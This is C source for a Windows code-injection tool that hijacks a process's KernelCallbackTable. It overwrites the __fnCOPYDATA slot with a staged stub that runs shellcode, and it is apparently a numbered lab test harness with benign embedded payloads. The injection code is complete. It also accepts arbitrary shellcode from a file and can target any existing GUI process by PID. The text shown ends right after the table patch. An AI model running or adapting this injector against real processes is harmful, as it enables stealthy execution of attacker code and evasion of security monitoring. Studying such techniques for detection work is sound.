/*
 * Technique 13: KernelCallbackTable injection
 *
 *   OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
 *               PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *   NtQueryInformationProcess(ProcessBasicInformation) -> target PEB
 *   ReadProcessMemory(PEB + 0x58) -> KernelCallbackTable pointer
 *   ReadProcessMemory(KernelCallbackTable + index*8) -> original callback
 *   VirtualAllocEx + WriteProcessMemory + VirtualProtectEx:
 *     - RX staged page with a callback wrapper stub + payload shellcode
 *     - RW page with a completion state word
 *   VirtualProtectEx + WriteProcessMemory: overwrite the callback table entry
 *     (default index 0 = __fnCOPYDATA) with the wrapper stub address.
 *   SendMessageTimeoutW(hwnd, WM_COPYDATA, ...) makes win32k dispatch the
 *   kernel callback through the overwritten table slot on the target's UI
 *   thread. The stub calls the payload, writes a completion marker, and
 *   returns cleanly. The injector then restores the original table entry and
 *   frees the staged buffers.
 *
 * No CreateRemoteThread, APC, thread context hijack, or target module patch
 * is used. The target must load user32.dll and own at least one top-level
 * window. The self-spawned lab victim creates a hidden window and pumps
 * messages so the target precondition exists.
 *
 * Test harness options:
 *   --pid <pid>           inject into an existing GUI process instead of spawning a victim
 *   --payload <name>      embedded payload: print_message (default), create_temp_file, exit_error
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime of the self-spawned victim process (default 20000)
 *   --timeout <ms>        wait for payload execution marker (default 5000)
 *   --callback-index <n>  KernelCallbackTable slot to overwrite (default 0 = __fnCOPYDATA)
 *   --victim-mode <mode>  victim mode for --victim or spawned victim: window (default)
 *   --keep-victim         leave a spawned victim running after the test
 *   --victim              internal mode: create a window/message loop and exit after --victim-wait
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>
#include <stddef.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define SETTLE_MS               150
#define POLL_MS                 10
#define WINDOW_WAIT_MS          3000

#define PEB_OFF_KERNEL_CALLBACK_TABLE 0x58ULL
#define DEFAULT_CALLBACK_INDEX        0u

#define CODE_PAGE_SIZE   0x1000u
#define DATA_PAGE_SIZE   0x1000u
#define PAYLOAD_OFFSET   0x100u
#define STATE_OFFSET     0x100u

#define STATE_IDLE       0u
#define STATE_RUNNING    1u
#define STATE_DONE       2u

#define VICTIM_WINDOW_CLASS L"procinj13_kct_window"
#define VICTIM_WINDOW_TITLE L"procinj13_kct_window"

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(
    HANDLE ProcessHandle, PROCESSINFOCLASS ProcessInformationClass,
    PVOID ProcessInformation, ULONG ProcessInformationLength,
    PULONG ReturnLength);

static const char *g_prog = "app.exe";
static pNtQueryInformationProcess g_pNtQueryInformationProcess = NULL;

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file|exit_error]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--callback-index INDEX] [--victim-mode window]\n"
        "       %*s [--keep-victim] [--victim]\n"
        "\n"
        "mechanism:\n"
        "  KernelCallbackTable injection. Reads the target PEB via\n"
        "  NtQueryInformationProcess(ProcessBasicInformation), follows\n"
        "  PEB+0x58 to the KernelCallbackTable, saves and overwrites the\n"
        "  __fnCOPYDATA slot (index 0 by default) with a staged wrapper stub,\n"
        "  and triggers it by sending WM_COPYDATA to a target window. The stub\n"
        "  calls the payload and writes a completion marker; the injector then\n"
        "  restores the original callback pointer. No remote thread or APC.\n"
        "preconditions:\n"
        "  Same-user x64 running GUI process that has loaded user32.dll and owns\n"
        "  at least one top-level window (--pid and an optional --callback-index).\n"
        "  The PEB KernelCallbackTable pointer at offset 0x58 must be non-NULL and\n"
        "  the selected slot must point into user32's callback table. Access rights:\n"
        "  PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |\n"
        "  PROCESS_QUERY_INFORMATION | SYNCHRONIZE. Windows must support\n"
        "  KeUserModeCallback/WM_COPYDATA dispatch (tested on Windows 11 23H2).\n"
        "  The lab victim (--victim --victim-mode window) creates an inactive\n"
        "  top-level window and pumps messages; that window is purely a test\n"
        "  precondition and a real target must already provide one.\n"
        "payloads:\n"
        "  print_message (default)  marker + MutaGen-ICE on inherited stdout for a\n"
        "                           spawned victim (marker only for existing --pid)\n"
        "  create_temp_file         marker + %%TEMP%%\\<target pid>.txt\n"
        "  exit_error               target exits with code 42 (self-spawned victims\n"
        "                           only; refused for --pid)\n"
        "  --shellcode FILE         arbitrary returning raw shellcode\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

/* Duplicate a standard handle so it can be inherited by the victim process.
 * This lets injected shellcode that writes to STD_OUTPUT_HANDLE appear in our
 * own captured stdout. */
static HANDLE duplicate_inheritable(HANDLE h)
{
    HANDLE dup = NULL;
    if (h == NULL || h == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    if (!DuplicateHandle(GetCurrentProcess(), h, GetCurrentProcess(),
                         &dup, 0, TRUE, DUPLICATE_SAME_ACCESS)) {
        return NULL;
    }
    return dup;
}

static BOOL spawn_victim(DWORD wait_ms, PROCESS_INFORMATION *pi)
{
    WCHAR exe[MAX_PATH];
    WCHAR cmdline[MAX_PATH + 160];
    STARTUPINFOW si;
    HANDLE h_in  = NULL;
    HANDLE h_out = NULL;
    HANDLE h_err = NULL;
    BOOL use_std = FALSE;
    BOOL ok;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return FALSE;
    }

    swprintf(cmdline, sizeof(cmdline) / sizeof(cmdline[0]),
             L"\"%ls\" --victim --victim-mode window --victim-wait %lu",
             exe, (unsigned long)wait_ms);

    h_in  = duplicate_inheritable(GetStdHandle(STD_INPUT_HANDLE));
    h_out = duplicate_inheritable(GetStdHandle(STD_OUTPUT_HANDLE));
    h_err = duplicate_inheritable(GetStdHandle(STD_ERROR_HANDLE));
    if (h_in != NULL && h_out != NULL && h_err != NULL) {
        use_std = TRUE;
    }

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (use_std) {
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = h_in;
        si.hStdOutput = h_out;
        si.hStdError  = h_err;
    }

    ZeroMemory(pi, sizeof(*pi));
    ok = CreateProcessW(exe, cmdline, NULL, NULL, TRUE, 0, NULL, NULL, &si, pi);
    if (!ok) {
        fprintf(stderr, "[-] CreateProcessW failed (error %lu)\n", GetLastError());
    }

    if (h_in)  CloseHandle(h_in);
    if (h_out) CloseHandle(h_out);
    if (h_err) CloseHandle(h_err);

    return ok;
}

static LRESULT CALLBACK victim_wndproc(HWND hwnd, UINT msg, WPARAM wparam, LPARAM lparam)
{
    if (msg == WM_DESTROY) {
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(hwnd, msg, wparam, lparam);
}

static int run_victim(DWORD wait_ms)
{
    HINSTANCE hinst = GetModuleHandleW(NULL);
    WNDCLASSEXW wc;
    HWND hwnd;
    MSG msg;
    ULONG_PTR start;

    ZeroMemory(&wc, sizeof(wc));
    wc.cbSize        = sizeof(wc);
    wc.lpfnWndProc   = victim_wndproc;
    wc.hInstance     = hinst;
    wc.lpszClassName = VICTIM_WINDOW_CLASS;

    if (!RegisterClassExW(&wc)) {
        DWORD err = GetLastError();
        if (err != ERROR_CLASS_ALREADY_EXISTS) {
            fprintf(stderr, "[-] victim RegisterClassExW failed (error %lu)\n",
                    (unsigned long)err);
            return 1;
        }
    }

    /* Hidden top-level window: still owns a real HWND and message queue and
     * makes user32 initialize PEB->KernelCallbackTable. */
    hwnd = CreateWindowExW(0, VICTIM_WINDOW_CLASS, VICTIM_WINDOW_TITLE,
                           WS_OVERLAPPEDWINDOW, CW_USEDEFAULT, CW_USEDEFAULT,
                           320, 200, NULL, NULL, hinst, NULL);
    if (!hwnd) {
        fprintf(stderr, "[-] victim CreateWindowExW failed (error %lu)\n",
                GetLastError());
        return 1;
    }

    printf("[*] victim mode=window: top-level GUI window created and pumping messages\n");

    start = GetTickCount64();
    for (;;) {
        ULONG_PTR elapsed = (ULONG_PTR)(GetTickCount64() - start);
        if (wait_ms != 0 && elapsed >= (ULONG_PTR)wait_ms) {
            break;
        }
        while (PeekMessageW(&msg, NULL, 0, 0, PM_REMOVE)) {
            if (msg.message == WM_QUIT) {
                DestroyWindow(hwnd);
                return 0;
            }
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        Sleep(POLL_MS);
    }

    DestroyWindow(hwnd);
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static int read_remote(HANDLE h_proc, uint64_t addr, void *buf, SIZE_T size)
{
    SIZE_T got = 0;
    if (!ReadProcessMemory(h_proc, (LPCVOID)(uintptr_t)addr, buf, size, &got) ||
        got != size) {
        return 0;
    }
    return 1;
}

static int write_remote(HANDLE h_proc, uint64_t addr, const void *buf, SIZE_T size)
{
    SIZE_T put = 0;
    if (!WriteProcessMemory(h_proc, (LPVOID)(uintptr_t)addr, buf, size, &put) ||
        put != size) {
        return 0;
    }
    return 1;
}

static int is_canonical_user_ptr(uint64_t p)
{
    return p >= 0x10000ULL && p < 0x0000800000000000ULL;
}

static int remote_ptr_is_executable(HANDLE h_proc, uint64_t addr)
{
    MEMORY_BASIC_INFORMATION mbi;
    SIZE_T n = VirtualQueryEx(h_proc, (LPCVOID)(uintptr_t)addr, &mbi, sizeof(mbi));
    DWORD prot;
    if (n != sizeof(mbi) || mbi.State != MEM_COMMIT) {
        return 0;
    }
    prot = mbi.Protect & 0xFF;
    return prot == PAGE_EXECUTE ||
           prot == PAGE_EXECUTE_READ ||
           prot == PAGE_EXECUTE_READWRITE ||
           prot == PAGE_EXECUTE_WRITECOPY;
}

static int remote_ptr_in_module(DWORD pid, uint64_t addr, WCHAR *name_out, size_t name_cap)
{
    HANDLE snap;
    MODULEENTRY32W me;
    int found = 0;

    if (name_out && name_cap) {
        name_out[0] = 0;
    }
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    me.dwSize = sizeof(me);
    if (Module32FirstW(snap, &me)) {
        do {
            uint64_t base = (uint64_t)(uintptr_t)me.modBaseAddr;
            uint64_t end = base + me.modBaseSize;
            if (addr >= base && addr < end) {
                if (name_out && name_cap) {
                    wcsncpy(name_out, me.szModule, name_cap - 1);
                    name_out[name_cap - 1] = 0;
                }
                found = 1;
                break;
            }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    return found;
}

/* Build the remote callback wrapper stub.
 *
 * The kernel callback dispatcher invokes the table slot as a normal x64
 * function. Preserve the callback result semantics by returning 0. */
static size_t build_stub(BYTE *b, uint64_t state_addr, uint64_t payload_addr)
{
    size_t n = 0;
    BYTE mov_rax[] = { 0x48, 0xB8 };                        /* mov rax, imm64 */
    BYTE set_running[] = { 0xC7, 0x00, 0x01, 0x00, 0x00, 0x00 };
    BYTE set_done[] = { 0xC7, 0x00, 0x02, 0x00, 0x00, 0x00 };
    BYTE call_seq[] = { 0x48, 0x83, 0xEC, 0x28,            /* sub rsp, 0x28 */
                        0xFF, 0xD0,                         /* call rax */
                        0x48, 0x83, 0xC4, 0x28 };           /* add rsp, 0x28 */
    BYTE ret_zero[] = { 0x31, 0xC0, 0xC3 };                 /* xor eax, eax; ret */

    memcpy(b + n, mov_rax, sizeof(mov_rax)); n += sizeof(mov_rax);
    memcpy(b + n, &state_addr, sizeof(state_addr)); n += sizeof(state_addr);
    memcpy(b + n, set_running, sizeof(set_running)); n += sizeof(set_running);

    memcpy(b + n, mov_rax, sizeof(mov_rax)); n += sizeof(mov_rax);
    memcpy(b + n, &payload_addr, sizeof(payload_addr)); n += sizeof(payload_addr);
    memcpy(b + n, call_seq, sizeof(call_seq)); n += sizeof(call_seq);

    memcpy(b + n, mov_rax, sizeof(mov_rax)); n += sizeof(mov_rax);
    memcpy(b + n, &state_addr, sizeof(state_addr)); n += sizeof(state_addr);
    memcpy(b + n, set_done, sizeof(set_done)); n += sizeof(set_done);

    memcpy(b + n, ret_zero, sizeof(ret_zero)); n += sizeof(ret_zero);
    return n;
}

typedef struct {
    DWORD pid;
    HWND  hwnd;
    int   prefer_visible;
    int   visible_seen;
    HWND  visible_hwnd;
} FIND_WINDOW_CTX;

static BOOL CALLBACK find_window_proc(HWND hwnd, LPARAM lp)
{
    FIND_WINDOW_CTX *ctx = (FIND_WINDOW_CTX *)lp;
    DWORD pid = 0;

    GetWindowThreadProcessId(hwnd, &pid);
    if (pid != ctx->pid) {
        return TRUE;
    }
    if (IsWindowVisible(hwnd)) {
        if (!ctx->visible_seen) {
            ctx->visible_seen = 1;
            ctx->visible_hwnd = hwnd;
        }
        if (ctx->prefer_visible) {
            ctx->hwnd = hwnd;
            return FALSE;
        }
    }
    if (!ctx->hwnd) {
        ctx->hwnd = hwnd;
    }
    return TRUE;
}

static HWND find_window_for_pid(DWORD pid, int prefer_visible)
{
    FIND_WINDOW_CTX ctx;
    ctx.pid = pid;
    ctx.hwnd = NULL;
    ctx.prefer_visible = prefer_visible;
    ctx.visible_seen = 0;
    ctx.visible_hwnd = NULL;
    EnumWindows(find_window_proc, (LPARAM)&ctx);
    if (prefer_visible && ctx.visible_hwnd) {
        return ctx.visible_hwnd;
    }
    return ctx.hwnd;
}

static HWND wait_for_window(DWORD pid, DWORD timeout_ms)
{
    DWORD start = GetTickCount();
    for (;;) {
        HWND hwnd = find_window_for_pid(pid, 1);
        if (hwnd) {
            return hwnd;
        }
        if (GetTickCount() - start >= timeout_ms) {
            return NULL;
        }
        Sleep(20);
    }
}

static int patch_callback_entry(HANDLE h_proc, uint64_t entry_addr,
                                uint64_t new_value, DWORD *old_protect_out)
{
    DWORD old_protect = 0;
    DWORD ignored = 0;
    uint64_t verify = 0;

    if (!VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)entry_addr,
                          sizeof(uint64_t), PAGE_READWRITE, &old_protect)) {
        fprintf(stderr, "[-] VirtualProtectEx(callback entry) failed (error %lu)\n",
                GetLastError());
        return 0;
    }
    if (!write_remote(h_proc, entry_addr, &new_value, sizeof(new_value))) {
        fprintf(stderr, "[-] WriteProcessMemory(callback entry) failed (error %lu)\n",
                GetLastError());
        VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)entry_addr,
                         sizeof(uint64_t), old_protect, &ignored);
        return 0;
    }
    if (!VirtualProtectEx(h_proc, (LPVOID)(uintptr_t)entry_addr,
                          sizeof(uint64_t), old_protect, &ignored)) {
        fprintf(stderr, "[-] VirtualProtectEx(restore entry protection) failed (error %lu)\n",
                GetLastError());
        return 0;
    }
    if (!read_remote(h_proc, entry_addr, &verify, sizeof(verify)) ||
        verify != new_value) {
        fprintf(stderr, "[-] callback entry read-back mismatch (wrote 0x%llx, read 0x%llx)\n",
                (unsigned long long)new_value, (unsigned long long)verify);
        return 0;
    }
    if (old_protect_out) {
        *old_protect_out = old_protect;
    }
    return 1;
}

int main(int argc, char **argv)
{
    DWORD target_pid = 0;
    DWORD victim_wait = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    const char *victim_mode_name = "window";
    unsigned long callback_index = DEFAULT_CALLBACK_INDEX;
    int keep_victim = 0;
    int victim_mode = 0;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    PROCESS_INFORMATION pi;
    BOOL spawned = FALSE;
    HANDLE h_proc = NULL;
    HANDLE h_ntdll = NULL;
    PROCESS_BASIC_INFORMATION pbi;
    NTSTATUS status;
    ULONG64 peb_addr = 0;
    ULONG64 kct_addr = 0;
    ULONG64 entry_addr = 0;
    ULONG64 orig_callback = 0;

    HWND hwnd = NULL;
    DWORD window_pid = 0;
    DWORD window_tid = 0;

    LPVOID remote_code = NULL;
    LPVOID remote_data = NULL;
    uint64_t code_addr = 0;
    uint64_t data_addr = 0;
    DWORD old_protect = 0;
    BYTE stub[PAYLOAD_OFFSET];
    size_t stub_len = 0;
    BYTE code_buf[CODE_PAGE_SIZE];
    BYTE data_buf[DATA_PAGE_SIZE];

    BOOL patched = FALSE;
    BOOL leave_remote = FALSE;
    BOOL process_exited = FALSE;
    DWORD process_code = 0;
    DWORD state = STATE_IDLE;
    DWORD start_ms = 0;
    DWORD elapsed_ms = 0;
    DWORD_PTR send_result = 0;
    LRESULT send_ret = 0;
    int rc = 1;
    int i;

    ZeroMemory(&pi, sizeof(pi));

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--victim-mode") == 0 && i + 1 < argc) {
            victim_mode_name = argv[++i];
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--callback-index") == 0 && i + 1 < argc) {
            callback_index = strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (victim_mode) {
        if (strcmp(victim_mode_name, "window") != 0) {
            fprintf(stderr, "[-] unsupported victim mode '%s' (only 'window' is implemented)\n",
                    victim_mode_name);
            return 2;
        }
        return run_victim(victim_wait);
    }

    setvbuf(stdout, NULL, _IONBF, 0);

    if (shellcode_path == NULL && strcmp(payload_name, "exit_error") == 0 &&
        target_pid != 0) {
        fprintf(stderr, "[-] refusing --payload exit_error with --pid: "
                        "exit_error is only allowed on a self-spawned victim\n");
        return 2;
    }
    if (callback_index > 0x1000u) {
        fprintf(stderr, "[-] invalid --callback-index %lu (expected 0..4096)\n",
                callback_index);
        return 2;
    }

    printf("[*] Technique 13: KernelCallbackTable injection\n");
    printf("[*] required precondition: GUI target with user32.dll loaded, non-NULL "
           "PEB+0x58 KernelCallbackTable, and a top-level window for WM_COPYDATA "
           "(lab victim --victim-mode window provides this)\n");

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
        if (!sc) {
            fprintf(stderr, "[-] unknown embedded payload '%s' "
                            "(try print_message, create_temp_file, exit_error)\n",
                    payload_name);
            return 2;
        }
    }
    if (!sc || sc_size == 0) {
        fprintf(stderr, "[-] no payload resolved\n");
        goto cleanup;
    }
    if ((uint64_t)PAYLOAD_OFFSET + sc_size > CODE_PAGE_SIZE) {
        fprintf(stderr, "[-] payload too large for staged page (%lu bytes, max %lu)\n",
                (unsigned long)sc_size,
                (unsigned long)(CODE_PAGE_SIZE - PAYLOAD_OFFSET));
        goto cleanup;
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    /* Resolve ntdll!NtQueryInformationProcess locally. */
    h_ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!h_ntdll) {
        fprintf(stderr, "[-] GetModuleHandleW(ntdll.dll) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    g_pNtQueryInformationProcess = (pNtQueryInformationProcess)(void *)
        GetProcAddress(h_ntdll, "NtQueryInformationProcess");
    if (!g_pNtQueryInformationProcess) {
        fprintf(stderr, "[-] GetProcAddress(NtQueryInformationProcess) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }

    /* Obtain a target PID. By default spawn our own GUI victim process. */
    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu\n", (unsigned long)target_pid);
        printf("[*] lab victim precondition: --victim-mode window creates a hidden "
               "top-level window and pumps messages for WM_COPYDATA (test harness only)\n");
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");

    /* 1. Find a top-level window owned by the target. */
    hwnd = wait_for_window(target_pid, spawned ? WINDOW_WAIT_MS : 0);
    if (!hwnd) {
        fprintf(stderr, "[-] no top-level window found for pid %lu\n",
                (unsigned long)target_pid);
        fprintf(stderr, "[-] precondition missing: target must be a GUI process "
                        "with a window/message loop\n");
        goto cleanup;
    }
    window_tid = GetWindowThreadProcessId(hwnd, &window_pid);
    if (window_pid != target_pid) {
        fprintf(stderr, "[-] window pid %lu does not match target pid %lu\n",
                (unsigned long)window_pid, (unsigned long)target_pid);
        goto cleanup;
    }
    {
        WCHAR cls[128];
        cls[0] = 0;
        GetClassNameW(hwnd, cls, (int)(sizeof(cls) / sizeof(cls[0])));
        printf("[+] target window: hwnd=0x%p class=%ls tid=%lu\n",
               (void *)hwnd, cls[0] ? cls : L"<unknown>",
               (unsigned long)window_tid);
    }

    /* 2. Open target without PROCESS_CREATE_THREAD. */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_QUERY_INFORMATION |
                         SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* Remove any stale side-effect marker so verification cannot false-pass. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR stale[MAX_PATH + 64];
        DWORD n = GetTempPathW(MAX_PATH, temp_dir);
        if (n == 0 || n >= MAX_PATH) {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
        swprintf(stale, sizeof(stale) / sizeof(stale[0]),
                 L"%ls%lu.txt", temp_dir, (unsigned long)target_pid);
        if (DeleteFileW(stale)) {
            printf("[*] removed pre-existing temp marker %ls\n", stale);
        }
    }

    /* 3. Query target PEB and read PEB+0x58 KernelCallbackTable pointer. */
    ZeroMemory(&pbi, sizeof(pbi));
    status = g_pNtQueryInformationProcess(h_proc, ProcessBasicInformation,
                                          &pbi, sizeof(pbi), NULL);
    if (status < 0 || !pbi.PebBaseAddress) {
        fprintf(stderr, "[-] NtQueryInformationProcess(ProcessBasicInformation) failed "
                        "(status=0x%08lx)\n", (unsigned long)status);
        goto cleanup;
    }
    peb_addr = (uint64_t)(uintptr_t)pbi.PebBaseAddress;
    printf("[+] target PEB: 0x%llx\n", (unsigned long long)peb_addr);

    if (!read_remote(h_proc, peb_addr + PEB_OFF_KERNEL_CALLBACK_TABLE,
                     &kct_addr, sizeof(kct_addr))) {
        fprintf(stderr, "[-] ReadProcessMemory(PEB+0x58) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    if (!is_canonical_user_ptr(kct_addr)) {
        fprintf(stderr, "[-] PEB+0x58 KernelCallbackTable pointer is invalid/NULL "
                        "(0x%llx)\n", (unsigned long long)kct_addr);
        fprintf(stderr, "[-] precondition missing: target has not loaded user32.dll "
                        "(not a GUI process)\n");
        goto cleanup;
    }
    entry_addr = kct_addr + (uint64_t)callback_index * sizeof(uint64_t);
    if (!read_remote(h_proc, entry_addr, &orig_callback, sizeof(orig_callback))) {
        fprintf(stderr, "[-] ReadProcessMemory(KernelCallbackTable[%lu]) failed "
                        "(error %lu)\n", callback_index, GetLastError());
        goto cleanup;
    }
    if (!is_canonical_user_ptr(orig_callback)) {
        fprintf(stderr, "[-] KernelCallbackTable[%lu] is NULL/invalid (0x%llx)\n",
                callback_index, (unsigned long long)orig_callback);
        goto cleanup;
    }
    printf("[+] KernelCallbackTable: 0x%llx (PEB+0x58)\n",
           (unsigned long long)kct_addr);
    {
        WCHAR mod_name[MAX_PATH];
        int in_mod = remote_ptr_in_module(target_pid, orig_callback,
                                          mod_name, sizeof(mod_name) / sizeof(mod_name[0]));
        int is_exec = remote_ptr_is_executable(h_proc, orig_callback);
        printf("[+] callback slot[%lu] at 0x%llx: original=0x%llx (%ls, %s)\n",
               callback_index, (unsigned long long)entry_addr,
               (unsigned long long)orig_callback,
               in_mod ? mod_name : L"<unknown module>",
               is_exec ? "executable" : "not executable");
        if (!is_exec) {
            fprintf(stderr, "[-] callback slot does not point to executable memory; "
                            "wrong --callback-index or unsupported layout\n");
            goto cleanup;
        }
    }

    /* 4. Stage RX code page (stub + payload) and RW state page. */
    remote_code = VirtualAllocEx(h_proc, NULL, CODE_PAGE_SIZE,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    remote_data = VirtualAllocEx(h_proc, NULL, DATA_PAGE_SIZE,
                                 MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_code || !remote_data) {
        fprintf(stderr, "[-] VirtualAllocEx failed (error %lu)\n", GetLastError());
        goto cleanup;
    }
    code_addr = (uint64_t)(uintptr_t)remote_code;
    data_addr = (uint64_t)(uintptr_t)remote_data;

    memset(stub, 0xCC, sizeof(stub));
    stub_len = build_stub(stub, data_addr + STATE_OFFSET, code_addr + PAYLOAD_OFFSET);
    if (stub_len > PAYLOAD_OFFSET) {
        fprintf(stderr, "[-] internal error: wrapper stub too large (%lu bytes)\n",
                (unsigned long)stub_len);
        goto cleanup;
    }
    memset(code_buf, 0xCC, sizeof(code_buf));
    memcpy(code_buf, stub, stub_len);
    memcpy(code_buf + PAYLOAD_OFFSET, sc, sc_size);
    if (!write_remote(h_proc, code_addr, code_buf, PAYLOAD_OFFSET + sc_size)) {
        fprintf(stderr, "[-] WriteProcessMemory(code) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    if (!VirtualProtectEx(h_proc, remote_code, CODE_PAGE_SIZE,
                          PAGE_EXECUTE_READ, &old_protect)) {
        fprintf(stderr, "[-] VirtualProtectEx(RW -> RX) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    memset(data_buf, 0, sizeof(data_buf));
    if (!write_remote(h_proc, data_addr, data_buf, sizeof(data_buf))) {
        fprintf(stderr, "[-] WriteProcessMemory(state page) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    printf("[+] staged stub=0x%llx (%lu bytes) payload=0x%llx (%lu bytes, RX)\n",
           (unsigned long long)code_addr, (unsigned long)stub_len,
           (unsigned long long)(code_addr + PAYLOAD_OFFSET),
           (unsigned long)sc_size);
    printf("[+] staged state marker at 0x%llx (RW)\n",
           (unsigned long long)(data_addr + STATE_OFFSET));

    /* 5. Overwrite the KernelCallbackTable slot with our wrapper stub. */
    patched = TRUE;
    if (!patch_callback_entry(h_proc, entry_addr, code_addr, NULL)) {
        goto cleanup;
    }
    printf("[+] KernelCallbackTable[%lu]: 0x%llx -> 0x%llx\n",
           callback_index, (unsigned long long)orig_callback,
           (unsigned long long)code_addr);
    printf("[*] waiting up to %lu ms for WM_COPYDATA callback dispatch\n",
           (unsigned long)timeout_ms);

